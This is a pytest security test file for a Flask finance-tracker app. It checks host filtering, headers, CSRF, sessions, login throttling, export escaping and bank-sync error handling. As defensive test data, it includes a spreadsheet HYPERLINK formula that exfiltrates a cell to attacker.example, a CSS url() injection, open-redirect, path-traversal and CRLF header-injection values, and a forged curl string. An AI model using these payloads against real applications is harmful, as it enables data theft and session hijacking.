"""Security hardening: host allow-list, headers, sessions, CSRF, exports, Sync."""
import csv
import io
import re
import ssl
import zipfile

import certifi
import openpyxl
import pytest

import app as ft
import sync_connectors
from sync_connectors import SyncError
from tests.helpers import make_account

SESSION_COOKIE = 'financetracker_session'


def add_expense(client, account_id, description, payee='', amount='12.50'):
    return client.post('/transactions/add', data={
        'account_id': account_id, 'transaction_type': 'expense', 'amount': amount,
        'description': description, 'payee': payee, 'date': '2026-01-10',
    })


# --- Host allow-list (DNS rebinding) -------------------------------------------

def test_untrusted_host_is_rejected(app):
    client = app.test_client()
    assert client.get('/login', base_url='http://attacker.example:8000').status_code == 400
    assert client.get('/login', base_url='http://127.0.0.1:8000').status_code == 200
    assert client.get('/login', base_url='http://localhost:8000').status_code == 200


@pytest.mark.parametrize('value', [None, '', ',', ' , '])
def test_blank_trusted_hosts_never_disables_the_check(value):
    assert ft.parse_trusted_hosts(value) == ['localhost', '127.0.0.1']


def test_extra_trusted_hosts_keep_localhost():
    assert ft.parse_trusted_hosts('finance.example.com, localhost') == [
        'localhost', '127.0.0.1', 'finance.example.com',
    ]


# --- Response headers -----------------------------------------------------------

def test_pages_carry_security_headers_and_are_not_cached(client):
    response = client.get('/dashboard')
    csp = response.headers['Content-Security-Policy']
    assert "frame-ancestors 'none'" in csp
    assert "connect-src 'self'" in csp
    assert "form-action 'self'" in csp
    assert response.headers['X-Frame-Options'] == 'DENY'
    assert response.headers['X-Content-Type-Options'] == 'nosniff'
    assert response.headers['Referrer-Policy'] == 'same-origin'
    assert response.headers['Cache-Control'] == 'no-store'


def test_csp_trusts_no_third_party_origin(client):
    csp = client.get('/dashboard').headers['Content-Security-Policy']
    assert 'http' not in csp
    assert "script-src 'self' 'unsafe-inline';" in csp


@pytest.mark.parametrize('path', ['/login', '/dashboard', '/sync'])
def test_pages_load_scripts_and_styles_only_from_this_app(app, client, path):
    page_client = client if path != '/login' else app.test_client()
    html = page_client.get(path).get_data(as_text=True)
    sources = re.findall(r'<(?:script|link)[^>]+(?:src|href)="([^"]+)"', html)
    assert sources
    assert all(source.startswith('/static/vendor/') for source in sources), sources


def test_vendored_assets_and_icon_fonts_are_served(app):
    anonymous = app.test_client()
    for path, mimetype in [
        ('/static/vendor/bootstrap-5.3.2/bootstrap.min.css', 'text/css'),
        ('/static/vendor/bootstrap-5.3.2/bootstrap.bundle.min.js', 'text/javascript'),
        ('/static/vendor/bootstrap-icons-1.11.1/bootstrap-icons.min.css', 'text/css'),
        ('/static/vendor/bootstrap-icons-1.11.1/fonts/bootstrap-icons.woff2', 'font/woff2'),
        ('/static/vendor/chart.js-4.4.0/chart.umd.js', 'text/javascript'),
    ]:
        response = anonymous.get(path)
        assert response.status_code == 200, path
        assert response.mimetype == mimetype, path
        assert response.headers.get('Cache-Control') != 'no-store'
        response.close()


def test_health_reveals_nothing_but_status(app):
    assert app.test_client().get('/health').get_json() == {'status': 'healthy'}


# --- Cross-site requests -------------------------------------------------------

def test_cross_site_post_is_refused_even_without_origin(client, db, user_id):
    response = client.post('/accounts/add', data={'name': 'X', 'account_type': 'checking', 'currency': 'EUR'},
                           headers={'Sec-Fetch-Site': 'cross-site'})
    assert response.status_code == 403
    assert db.execute("SELECT COUNT(*) FROM accounts WHERE name = 'X'").fetchone()[0] == 0


def test_other_site_cannot_trigger_a_database_download(client):
    assert client.get('/export/database', headers={'Sec-Fetch-Site': 'cross-site'}).status_code == 403
    assert client.get('/export/full.zip', headers={'Sec-Fetch-Site': 'same-site'}).status_code == 403
    response = client.get('/export/database', headers={'Sec-Fetch-Site': 'same-origin'})
    assert response.status_code == 200
    assert response.headers['Cache-Control'] == 'no-store'


def test_bank_callback_still_works_as_a_cross_site_navigation(client):
    response = client.get('/sync/callback?error=access_denied', headers={'Sec-Fetch-Site': 'cross-site'})
    assert response.status_code == 302


def test_413_does_not_redirect_to_another_site(client):
    with ft.app.test_request_context('/', headers={'Referer': 'https://attacker.example/x'}):
        response = ft.upload_too_large(None)
    assert response.headers['Location'] == '/dashboard'


# --- Sessions --------------------------------------------------------------------

def test_logout_invalidates_copies_of_the_session_cookie(app, client):
    copied = client.get_cookie(SESSION_COOKIE).value
    client.post('/logout')

    thief = app.test_client()
    thief.set_cookie(SESSION_COOKIE, copied)
    response = thief.get('/dashboard')
    assert response.status_code == 302
    assert '/login' in response.headers['Location']


def test_old_style_cookie_with_bare_user_id_is_rejected(app, user_id):
    with app.test_request_context():
        assert ft.load_user(str(user_id)) is None


def test_password_change_signs_out_other_sessions(app, client):
    copied = client.get_cookie(SESSION_COOKIE).value
    response = client.post('/options/password', data={
        'current_password': 'secret123', 'new_password': 'a-better-passphrase',
        'confirm_password': 'a-better-passphrase',
    })
    assert response.status_code == 302
    assert client.get('/dashboard').status_code == 200  # this browser stays logged in

    other = app.test_client()
    other.set_cookie(SESSION_COOKIE, copied)
    assert other.get('/dashboard').status_code == 302

    fresh = app.test_client()
    assert fresh.post('/login', data={'username': 'tester', 'password': 'secret123'}).status_code == 200
    assert fresh.post('/login', data={'username': 'tester', 'password': 'a-better-passphrase'}).status_code == 302


def test_password_change_requires_the_current_password(client):
    client.post('/options/password', data={
        'current_password': 'wrong', 'new_password': 'a-better-passphrase',
        'confirm_password': 'a-better-passphrase',
    })
    fresh = ft.app.test_client()
    assert fresh.post('/login', data={'username': 'tester', 'password': 'secret123'}).status_code == 302


def test_login_returns_to_the_page_that_asked_for_it(app, client):
    client.post('/logout')
    redirect_to_login = client.get('/transactions')
    login_page = client.get(redirect_to_login.headers['Location']).get_data(as_text=True)
    action = re.search(r'<form method="POST" action="([^"]+)"', login_page).group(1)
    assert 'next=' in action
    response = client.post(action.replace('&amp;', '&'), data={'username': 'tester', 'password': 'secret123'})
    assert response.headers['Location'] == '/transactions'


@pytest.mark.parametrize('target', [
    '//attacker.example/x',
    '/accounts/1/delete',      # POST-only: the browser would get a 405
    '/export/database',        # a link from another site must not start the download
    '/%65xport/database',
    '/transactions/../export/database',
    '/static/../export/database',
    '/static/vendor/%2e%2e/%2E%2e/export/database',
    '/transactions\r\nSet-Cookie: x=1',
    '/\n/attacker.example/x',
    '/no-such-page',
])
def test_login_ignores_a_next_it_should_not_follow(app, client, target):
    client.post('/logout')
    response = client.post('/login', query_string={'next': target},
                           data={'username': 'tester', 'password': 'secret123'})
    assert response.headers['Location'] == '/dashboard'


def test_login_keeps_a_next_with_a_query_string(app, client):
    client.post('/logout')
    response = client.post('/login', query_string={'next': '/transactions?page=2'},
                           data={'username': 'tester', 'password': 'secret123'})
    assert response.headers['Location'] == '/transactions?page=2'


def test_login_is_throttled_after_repeated_failures(app, client):
    attacker = app.test_client()
    for _ in range(ft.LOGIN_MAX_FAILURES):
        assert attacker.post('/login', data={'username': 'tester', 'password': 'nope'}).status_code == 200
    response = attacker.post('/login', data={'username': 'tester', 'password': 'secret123'})
    assert response.status_code == 429


def test_successful_login_resets_the_failure_count(app, client):
    owner = app.test_client()
    for _ in range(ft.LOGIN_MAX_FAILURES - 1):
        owner.post('/login', data={'username': 'tester', 'password': 'typo'})
    assert owner.post('/login', data={'username': 'tester', 'password': 'secret123'}).status_code == 302
    owner.post('/logout')
    owner.post('/login', data={'username': 'tester', 'password': 'typo'})
    assert owner.post('/login', data={'username': 'tester', 'password': 'secret123'}).status_code == 302


def test_guesses_at_other_usernames_do_not_lock_the_owner_out(app, client):
    attacker = app.test_client()
    for attempt in range(ft.LOGIN_MAX_FAILURES * 2):
        attacker.post('/login', data={'username': f'admin{attempt % 2}', 'password': 'x'})
    assert app.test_client().post('/login', data={'username': 'tester', 'password': 'secret123'}).status_code == 302


def test_password_change_is_throttled(client):
    for _ in range(ft.LOGIN_MAX_FAILURES):
        client.post('/options/password', data={
            'current_password': 'guess', 'new_password': 'a-better-passphrase',
            'confirm_password': 'a-better-passphrase',
        })
    client.post('/options/password', data={
        'current_password': 'secret123', 'new_password': 'a-better-passphrase',
        'confirm_password': 'a-better-passphrase',
    })
    fresh = ft.app.test_client()
    assert fresh.post('/login', data={'username': 'tester', 'password': 'secret123'}).status_code == 302


def test_new_password_typos_do_not_lock_the_owner_out(client):
    for _ in range(ft.LOGIN_MAX_FAILURES + 2):
        client.post('/options/password', data={
            'current_password': 'secret123', 'new_password': 'a-better-passphrase',
            'confirm_password': 'a-better-passphrase-typo',
        })
    client.post('/options/password', data={
        'current_password': 'secret123', 'new_password': 'a-better-passphrase',
        'confirm_password': 'a-better-passphrase',
    })
    fresh = ft.app.test_client()
    assert fresh.post('/login', data={'username': 'tester', 'password': 'a-better-passphrase'}).status_code == 302


# --- Secret key ----------------------------------------------------------------

@pytest.mark.parametrize('key', [
    'dev-secret-key-change-in-production', 'change-this-in-production',
    'your-secret-key-change-this-in-production', 'your-random-secret-key', 'short',
])
def test_published_or_short_secret_keys_are_refused(monkeypatch, key):
    monkeypatch.setenv('SECRET_KEY', key)
    with pytest.raises(RuntimeError):
        ft.load_secret_key()


def test_generated_secret_key_is_persisted(monkeypatch, tmp_path):
    monkeypatch.delenv('SECRET_KEY', raising=False)
    monkeypatch.setenv('SECRET_KEY_FILE', str(tmp_path / 'secret_key'))
    first = ft.load_secret_key()
    assert len(first) == 64
    assert ft.load_secret_key() == first
    assert sorted(p.name for p in tmp_path.iterdir()) == ['secret_key']  # no temp file left


def test_empty_secret_key_file_is_repaired(monkeypatch, tmp_path):
    path = tmp_path / 'secret_key'
    path.write_text('')
    monkeypatch.delenv('SECRET_KEY', raising=False)
    monkeypatch.setenv('SECRET_KEY_FILE', str(path))
    key = ft.load_secret_key()
    assert len(key) == 64
    assert path.read_text() == key


@pytest.mark.parametrize('content', ['changeme', 'dev-secret-key-change-in-production\n', 'short'])
def test_placeholder_or_short_secret_key_file_is_refused(monkeypatch, tmp_path, content):
    path = tmp_path / 'secret_key'
    path.write_text(content)
    monkeypatch.delenv('SECRET_KEY', raising=False)
    monkeypatch.setenv('SECRET_KEY_FILE', str(path))
    with pytest.raises(RuntimeError, match='Delete the file'):
        ft.load_secret_key()
    assert path.read_text() == content  # never overwritten behind your back


# --- Exports: spreadsheet formula injection ------------------------------------

FORMULA = '=HYPERLINK("https://attacker.example/?"&A1,"click")'


def test_csv_export_neutralises_formulas_but_not_negative_amounts(client, db, user_id):
    account_id = make_account(db, user_id)
    add_expense(client, account_id, FORMULA, payee='@SUM(1+1)')

    text = client.get('/export/transactions').data.decode('utf-8')
    row = next(csv.DictReader(io.StringIO(text)))
    assert row['DESCRIPTION'] == "'" + FORMULA
    assert row['PAYEE'] == "'@SUM(1+1)"
    assert row['AMOUNT'].startswith('-') and not row['AMOUNT'].startswith("'")


def test_escaped_backup_restores_the_original_text(client, db, user_id):
    account_id = make_account(db, user_id)
    add_expense(client, account_id, FORMULA)
    payload = client.get('/export/full.zip').data
    db.execute('DELETE FROM transactions')
    db.commit()

    client.post('/import/full', data={'package_file': (io.BytesIO(payload), 'backup.zip')},
                content_type='multipart/form-data')

    assert db.execute('SELECT description FROM transactions').fetchone()[0] == FORMULA


@pytest.mark.parametrize('text', [FORMULA, "'-20% promo code", "'plain", "''=x", '+34 600 111 222', '-'])
def test_spreadsheet_escape_round_trips_exactly(text):
    assert ft.spreadsheet_unescape(ft.spreadsheet_safe(text)) == text


def test_backup_round_trip_keeps_leading_apostrophes(client, db, user_id):
    account_id = make_account(db, user_id)
    add_expense(client, account_id, "'-20% promo code", payee="'plain")
    payload = client.get('/export/full.zip').data
    db.execute('DELETE FROM transactions')
    db.commit()

    client.post('/import/full', data={'package_file': (io.BytesIO(payload), 'backup.zip')},
                content_type='multipart/form-data')

    row = db.execute('SELECT description, payee FROM transactions').fetchone()
    assert tuple(row) == ("'-20% promo code", "'plain")


def test_transactions_csv_export_reimports_unchanged(client, db, user_id):
    account_id = make_account(db, user_id)
    add_expense(client, account_id, '+34 600 111 222 Bizum', payee='-')
    add_expense(client, account_id, '=Mercadona', payee='@tag dinner')
    before = db.execute('SELECT id_transaction, description, payee FROM transactions ORDER BY id').fetchall()

    exported = client.get('/export/transactions').data
    response = client.post('/import', data={
        'file': (io.BytesIO(exported), 'transactions.csv'), 'account_id': account_id, 'skip_header': 'on',
    }, content_type='multipart/form-data', follow_redirects=True)

    assert b'updated 2 existing transactions' in response.data
    after = db.execute('SELECT id_transaction, description, payee FROM transactions ORDER BY id').fetchall()
    assert [tuple(r) for r in after] == [tuple(r) for r in before]


def test_xlsx_export_keeps_formula_text_as_text(client, db, user_id):
    account_id = make_account(db, user_id)
    add_expense(client, account_id, FORMULA)

    workbook = openpyxl.load_workbook(io.BytesIO(client.get('/export/full.xlsx').data))
    sheet = workbook['Transactions']
    headers = [cell.value for cell in sheet[1]]
    cell = sheet.cell(row=2, column=headers.index('DESCRIPTION') + 1)
    assert cell.value == FORMULA
    assert cell.data_type == 's'


# --- Backup restore limits -----------------------------------------------------

def test_backup_with_duplicate_member_names_is_refused(client, db, user_id):
    out = io.BytesIO()
    with zipfile.ZipFile(out, 'w') as archive:
        for _ in range(2):
            archive.writestr('accounts.csv', 'ACCOUNT_NAME,ACCOUNT_TYPE,CURRENCY\nDup,checking,EUR\n')
    before = db.execute('SELECT COUNT(*) FROM accounts').fetchone()[0]

    response = client.post('/import/full', data={'package_file': (io.BytesIO(out.getvalue()), 'backup.zip')},
                           content_type='multipart/form-data', follow_redirects=True)

    assert b'too large or malformed' in response.data
    assert db.execute('SELECT COUNT(*) FROM accounts').fetchone()[0] == before


# --- Category colours ----------------------------------------------------------

def test_migration_normalises_legacy_category_colors(app, db, user_id):
    db.execute("UPDATE categories SET color = 'red;background:url(https://attacker.example)'")
    db.commit()
    ft.migrate_normalize_category_colors(db)
    assert {row[0] for row in db.execute('SELECT color FROM categories')} == {ft.DEFAULT_CATEGORY_COLOR}


# --- Outbound requests ---------------------------------------------------------

def test_outbound_fetches_refuse_plain_http():
    with pytest.raises(ValueError):
        ft.fetch_url_bytes('http://example.com/rates.xml')


# --- Sync page -----------------------------------------------------------------

def test_bank_callback_error_from_elsewhere_keeps_the_pending_connection(client):
    with client.session_transaction() as sess:
        sess['enable_banking_state'] = {'state': 'expected-state', 'source': 'bankinter'}

    client.get('/sync/callback?error=x&error_description=Call+this+number')
    with client.session_transaction() as sess:
        assert sess['enable_banking_state']['state'] == 'expected-state'
        assert not any('Call this number' in message for _, message in sess.get('_flashes', []))

    client.get('/sync/callback?error=access_denied&state=expected-state')
    with client.session_transaction() as sess:
        assert 'enable_banking_state' not in sess


def test_revolut_curl_must_target_app_revolut_com():
    curl = "curl 'https://attacker.example/x?app.revolut.com&walletId=1' -H 'x-device-id: d' -b 'c=1'"
    with pytest.raises(SyncError):
        sync_connectors.parse_revolut_curl(curl)


def test_forged_bank_callback_with_a_code_keeps_the_pending_connection(client):
    with client.session_transaction() as sess:
        sess['enable_banking_state'] = {'state': 'expected-state', 'source': 'bankinter'}
    client.get('/sync/callback?code=attacker-code&state=forged')
    with client.session_transaction() as sess:
        assert sess['enable_banking_state']['state'] == 'expected-state'


def test_revolut_expired_session_is_reported_before_parsing(monkeypatch):
    class Expired:
        status_code = 401

        def json(self):
            raise ValueError('not json')

    monkeypatch.setattr(sync_connectors.requests, 'get', lambda *a, **k: Expired())
    session = {'headers': {}, 'cookie': 'c', 'device_id': 'd', 'wallet_id': 'w', 'pocket_id': ''}
    with pytest.raises(SyncError, match='session expired'):
        sync_connectors.fetch_revolut_transactions(session, ft.datetime.now().date())


def test_form_errors_redirect_to_a_relative_path(client, db, user_id):
    account_id = make_account(db, user_id)
    response = add_expense(client, account_id, 'x', amount='not-a-number')
    assert response.status_code == 302
    assert response.headers['Location'].startswith('/')


def test_revolut_request_errors_do_not_echo_the_session(monkeypatch):
    def fail(*args, **kwargs):
        raise sync_connectors.requests.exceptions.InvalidHeader('bad header value: credentials=SECRET')

    monkeypatch.setattr(sync_connectors.requests, 'get', fail)
    session = {'headers': {}, 'cookie': 'credentials=SECRET', 'device_id': 'd', 'wallet_id': 'w', 'pocket_id': ''}
    with pytest.raises(SyncError) as excinfo:
        sync_connectors.fetch_revolut_transactions(session, ft.datetime.now().date())
    assert 'SECRET' not in str(excinfo.value)


class FakeHTTPResponse:
    def __init__(self, status_code=200, body=b'{}'):
        self.status_code = status_code
        self.body = body
        self.closed = False

    def iter_content(self, chunk_size):
        for start in range(0, len(self.body), chunk_size):
            yield self.body[start:start + chunk_size]

    def close(self):
        self.closed = True


def stub_enable_banking(monkeypatch, *responses):
    """A client whose requests answer with `responses` in order; returns the call log."""
    calls = []
    queue = list(responses)

    def fake_request(method, url, **kwargs):
        calls.append(kwargs)
        return queue.pop(0)

    monkeypatch.setattr(sync_connectors.requests, 'request', fake_request)
    client = object.__new__(sync_connectors.EnableBankingClient)
    monkeypatch.setattr(client, '_token', lambda: 'token', raising=False)
    return client, calls


def test_revolut_redirect_is_not_followed(monkeypatch):
    calls = []

    def fake_get(url, **kwargs):
        calls.append(kwargs)
        return FakeHTTPResponse(302, b'')

    monkeypatch.setattr(sync_connectors.requests, 'get', fake_get)
    session = {'headers': {}, 'cookie': 'c', 'device_id': 'd', 'wallet_id': 'w', 'pocket_id': ''}
    with pytest.raises(SyncError, match='redirect'):
        sync_connectors.fetch_revolut_transactions(session, ft.datetime.now().date())
    assert calls[0]['allow_redirects'] is False


class DroppedHTTPResponse(FakeHTTPResponse):
    def iter_content(self, chunk_size):
        yield b'{"transac'
        raise sync_connectors.requests.exceptions.ChunkedEncodingError('Connection broken: credentials=SECRET')


def test_a_connection_dropped_mid_body_is_a_sync_error(monkeypatch):
    client, _ = stub_enable_banking(monkeypatch, DroppedHTTPResponse(200))
    with pytest.raises(SyncError, match=r'request failed \(ChunkedEncodingError\)') as excinfo:
        client.fetch_balance('uid')
    assert 'SECRET' not in str(excinfo.value)


def test_enable_banking_redirect_is_refused(monkeypatch):
    response = FakeHTTPResponse(307, b'')
    client, calls = stub_enable_banking(monkeypatch, response)
    with pytest.raises(SyncError, match='redirect'):
        client.create_session('code')
    assert calls[0]['allow_redirects'] is False
    assert response.closed


def test_enable_banking_oversized_response_is_refused(monkeypatch):
    monkeypatch.setattr(sync_connectors, 'SYNC_MAX_RESPONSE_BYTES', 1000)
    client, _ = stub_enable_banking(monkeypatch, FakeHTTPResponse(200, b'{"balances": [' + b' ' * 5000 + b']}'))
    with pytest.raises(SyncError, match='large'):
        client.fetch_balance('uid')


@pytest.mark.parametrize('body', [b'<html>maintenance</html>', b'[1, 2]', b'\xff\xfe'])
def test_enable_banking_unexpected_success_body_is_a_sync_error(monkeypatch, body):
    client, _ = stub_enable_banking(monkeypatch, FakeHTTPResponse(200, body))
    with pytest.raises(SyncError):
        client.fetch_balance('uid')


def test_enable_banking_error_with_non_object_json_is_a_sync_error(monkeypatch):
    client, _ = stub_enable_banking(monkeypatch, FakeHTTPResponse(500, b'["oops"]'))
    with pytest.raises(SyncError, match='500'):
        client.fetch_balance('uid')


def test_enable_banking_pagination_stops_on_a_repeated_key(monkeypatch):
    page = b'{"transactions": [], "continuation_key": "same"}'
    client, calls = stub_enable_banking(monkeypatch, *[FakeHTTPResponse(200, page) for _ in range(3)])
    with pytest.raises(SyncError, match='pages'):
        client.fetch_transactions('uid', ft.datetime.now().date())
    assert len(calls) == 2


def flashed_messages(client):
    with client.session_transaction() as sess:
        return [message for _, message in sess.get('_flashes', [])]


def test_unexpected_sync_error_is_a_message_not_a_500(monkeypatch, client):
    def explode(db, user_id, curl_text):
        raise RuntimeError(f'failed while holding {curl_text}')

    monkeypatch.setattr(ft, 'sync_revolut', explode)
    response = client.post('/sync/revolut', data={'curl': "curl 'x' -b 'session=SECRET'"})
    assert response.status_code == 302
    messages = flashed_messages(client)
    assert messages == ['Revolut: unexpected error (RuntimeError).']
    assert not any('SECRET' in message for message in messages)


def test_sync_all_rolls_back_a_failed_step(monkeypatch, client, db, user_id):
    ft.set_user_setting(db, user_id, 'bank_import.trade_republic', {'account_id': 1})
    db.commit()

    def half_done_revolut(db_, user_id_, curl_text):
        ft.set_user_setting(db_, user_id_, 'half.written', True)
        raise KeyError('id')

    def trade_republic_commits(db_, user_id_):
        db_.commit()
        return [('Trade Republic: ok.', 'success')]

    monkeypatch.setattr(ft, 'sync_revolut', half_done_revolut)
    monkeypatch.setattr(ft, 'sync_trade_republic', trade_republic_commits)
    client.post('/sync/all', data={'curl': 'curl x'})
    assert flashed_messages(client) == ['Revolut: unexpected error (KeyError).', 'Trade Republic: ok.']
    assert db.execute("SELECT COUNT(*) FROM user_settings WHERE setting_key = 'half.written'").fetchone()[0] == 0


def test_trade_republic_price_failure_keeps_the_import_messages(monkeypatch, client):
    monkeypatch.setattr(sync_connectors, 'fetch_trade_republic_events', lambda since, cache_dir: [])
    monkeypatch.setattr(sync_connectors, 'trade_republic_events_to_csv', lambda events: ('', {}))
    monkeypatch.setattr(ft, 'check_trade_republic_ids', lambda *args: None)
    monkeypatch.setattr(ft, 'save_sync_file', lambda *args: 'f.csv')
    monkeypatch.setattr(ft, 'import_synced_source', lambda *args, **kwargs: [('Trade Republic: imported 2 new.', 'success')])

    def portfolio():
        raise sync_connectors.requests.exceptions.ConnectionError('token=SECRET')

    monkeypatch.setattr(sync_connectors, 'fetch_trade_republic_portfolio', portfolio)
    client.post('/sync/trade_republic')
    assert flashed_messages(client) == [
        'Trade Republic: imported 2 new.',
        'Trade Republic: prices not updated: unexpected error (ConnectionError).',
    ]


def test_bank_connect_unexpected_error_is_a_message(monkeypatch, client):
    def broken_client():
        raise ValueError('Could not deserialize key data: SECRET-KEY-BYTES')

    monkeypatch.setattr(ft, 'enable_banking_client', broken_client)
    response = client.post('/sync/bank/bankinter/connect')
    assert response.status_code == 302
    assert flashed_messages(client) == ['Bankinter: unexpected error (ValueError).']


@pytest.mark.parametrize('names, expected', [
    (['Banking Circle', 'ING'], 'ING'),
    (['Banking Circle', 'ING España'], 'ING España'),
])
def test_find_aspsp_matches_whole_words_only(monkeypatch, names, expected):
    client = object.__new__(sync_connectors.EnableBankingClient)
    monkeypatch.setattr(client, '_request', lambda *a, **k: {'aspsps': [{'name': n} for n in names]}, raising=False)
    assert client.find_aspsp('ING', 'ES')['name'] == expected


def test_find_aspsp_refuses_a_substring_match(monkeypatch):
    client = object.__new__(sync_connectors.EnableBankingClient)
    monkeypatch.setattr(client, '_request', lambda *a, **k: {'aspsps': [{'name': 'Banking Circle'}]}, raising=False)
    with pytest.raises(SyncError):
        client.find_aspsp('ING', 'ES')


def test_https_context_verifies_and_trusts_certifi_roots():
    context = ft.https_context()
    assert context.verify_mode == ssl.CERT_REQUIRED and context.check_hostname
    bundle = ssl.create_default_context(cafile=certifi.where())
    assert set(bundle.get_ca_certs(binary_form=True)) <= set(context.get_ca_certs(binary_form=True))
